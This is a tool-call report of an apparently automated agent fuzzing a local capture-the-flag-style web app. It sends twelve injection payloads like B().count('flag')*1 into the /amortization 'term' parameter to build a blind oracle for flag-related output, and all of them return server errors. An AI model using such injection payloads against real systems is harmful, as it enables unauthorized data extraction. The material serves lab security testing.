# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpQEcVUZtkIpq4JzlUQLDpyHsz
- **Identifier**: fullchain_count_oracle

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y
https: auto
max-body-size: 60
max-requests: 12
method: GET
packet: "GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
variables:
    expr:
        - B().count(%27flag%27)*1
        - B().count(%27FLAG%27)*1
        - B().count(%27CTF%27)*1
        - B().count(%27ctf%27)*1
        - B().count(%27cat%27)*1
        - B().count(%27denied%27)*1
        - B().count(%27Permission%27)*1
        - B().count(%27f%27)*1
        - B().count(%27lag%27)*1
        - B().count(%27 No%27)*1
        - B().count(%27file%27)*1
        - B().count(%27such%27)*1
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 53,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27flag%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27flag%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2112377998.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27flag%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 38,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27FLAG%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27FLAG%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1906973098.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27FLAG%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 47,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27CTF%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27CTF%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-487903625.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27CTF%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 67,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27ctf%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27ctf%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1858092002.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27ctf%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 62,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27cat%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27cat%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-660781814.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27cat%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27denied%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27denied%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 155,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2576161582.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27denied%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27Permission%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27Permission%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 159,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3637689673.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27Permission%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27f%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27f%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 150,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3815466102.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27f%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 56,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27lag%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27lag%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2940390523.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27lag%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 342,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27 No%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27 No%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 342\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.01//EN\" \"http://www.w3.org/TR/html4/strict.dtd\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eYour browser sent a request that this server could not understand.\u003cbr /\u003e\n\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.67 (Debian) Server at 172.23.0.3 Port 80\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1814182215.txt",
      "response_preview": "HTTP/1.1 400 Bad Request\r\nDate: Mon, 30 Nov 2026 13:22:01 GM",
      "response_received": true,
      "response_size": 524,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27 No%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 46,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27file%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27file%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4226411105.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27file%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27such%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27such%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:22:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1184153032.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27such%27)*1"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4081536976.txt",
  "request_completed_count": 12,
  "request_count": 12,
  "request_sent_count": 12,
  "response_received_count": 12,
  "status_code_distribution": {
    "400": 1,
    "500": 11
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 12 requests, concurrent=5 ===
[info] [2/12] http://127.0.0.1:32821/amortization?term=B().count(%27FLAG%27)*1 -> status=500, body=265 bytes, duration=38ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/12] http://127.0.0.1:32821/amortization?term=B().count(%27CTF%27)*1 -> status=500, body=265 bytes, duration=47ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/12] http://127.0.0.1:32821/amortization?term=B().count(%27flag%27)*1 -> status=500, body=265 bytes, duration=53ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/12] http://127.0.0.1:32821/amortization?term=B().count(%27cat%27)*1 -> status=500, body=265 bytes, duration=62ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/12] http://127.0.0.1:32821/amortization?term=B().count(%27ctf%27)*1 -> status=500, body=265 bytes, duration=67ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/12] http://127.0.0.1:32821/amortization?term=B().count(%27 No%27)*1 -> status=400, body=342 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/12] http://127.0.0.1:32821/amortization?term=B().count(%27denied%27)*1 -> status=500, body=265 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/12] http://127.0.0.1:32821/amortization?term=B().count(%27Permission%27)*1 -> status=500, body=265 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/12] http://127.0.0.1:32821/amortization?term=B().count(%27f%27)*1 -> status=500, body=265 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/12] http://127.0.0.1:32821/amortization?term=B().count(%27lag%27)*1 -> status=500, body=265 bytes, duration=56ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:32821/amortization?term=B().count(%27file%27)*1 -> status=500, body=265 bytes, duration=46ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:32821/amortization?term=B().count(%27such%27)*1 -> status=500, body=265 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4081536976.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[400:1 500:11]

--- Request #1 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27flag%27)*1
Path: /amortization?term=B().count(%27flag%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 53ms
request #1 packet (preview):
GET /amortization?term=B().count(%27flag%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2112377998.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #2 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27FLAG%27)*1
Path: /amortization?term=B().count(%27FLAG%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 38ms
request #2 packet (preview):
GET /amortization?term=B().count(%27FLAG%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1906973098.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #3 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27CTF%27)*1
Path: /amortization?term=B().count(%27CTF%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 47ms
request #3 packet (preview):
GET /amortization?term=B().count(%27CTF%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-487903625.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #4 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27ctf%27)*1
Path: /amortization?term=B().count(%27ctf%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 67ms
request #4 packet (preview):
GET /amortization?term=B().count(%27ctf%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1858092002.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #5 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27cat%27)*1
Path: /amortization?term=B().count(%27cat%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 62ms
request #5 packet (preview):
GET /amortization?term=B().count(%27cat%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-660781814.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Mon, 30 Nov 2026 1

--- Request #6 ---
URL: http://127.0.0.1:32821/amortization?term=B().count(%27denied%27)*1
Path: /amortization?term=B().count(%27denied%27)*1
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 52ms
request #6 packet (preview):
GET /amortization?term=B().count(%27denied%27)*1 HTTP/1.1
Host: 127.0.0.1:32821
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2576161582.txt
Response (truncated):
HTTP/1.1 500 INTERNAL SERVER ERROR
